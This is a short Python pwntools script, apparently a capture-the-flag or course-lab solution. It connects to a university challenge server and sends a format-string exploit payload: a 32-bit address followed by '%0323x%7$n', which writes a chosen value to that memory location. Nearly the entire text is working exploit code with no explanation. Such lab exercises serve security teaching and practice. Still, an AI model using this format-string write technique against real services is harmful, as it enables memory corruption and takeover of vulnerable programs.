from pwn import *

HOST = "mustard.stt.rnl.tecnico.ulisboa.pt"
PORT = 25194

io = remote(HOST, PORT)

payload = p32(0x0804c040) + b"%0323x%7$n"

io.sendline(payload)

response = io.recvall().decode("latin-1")

print(response)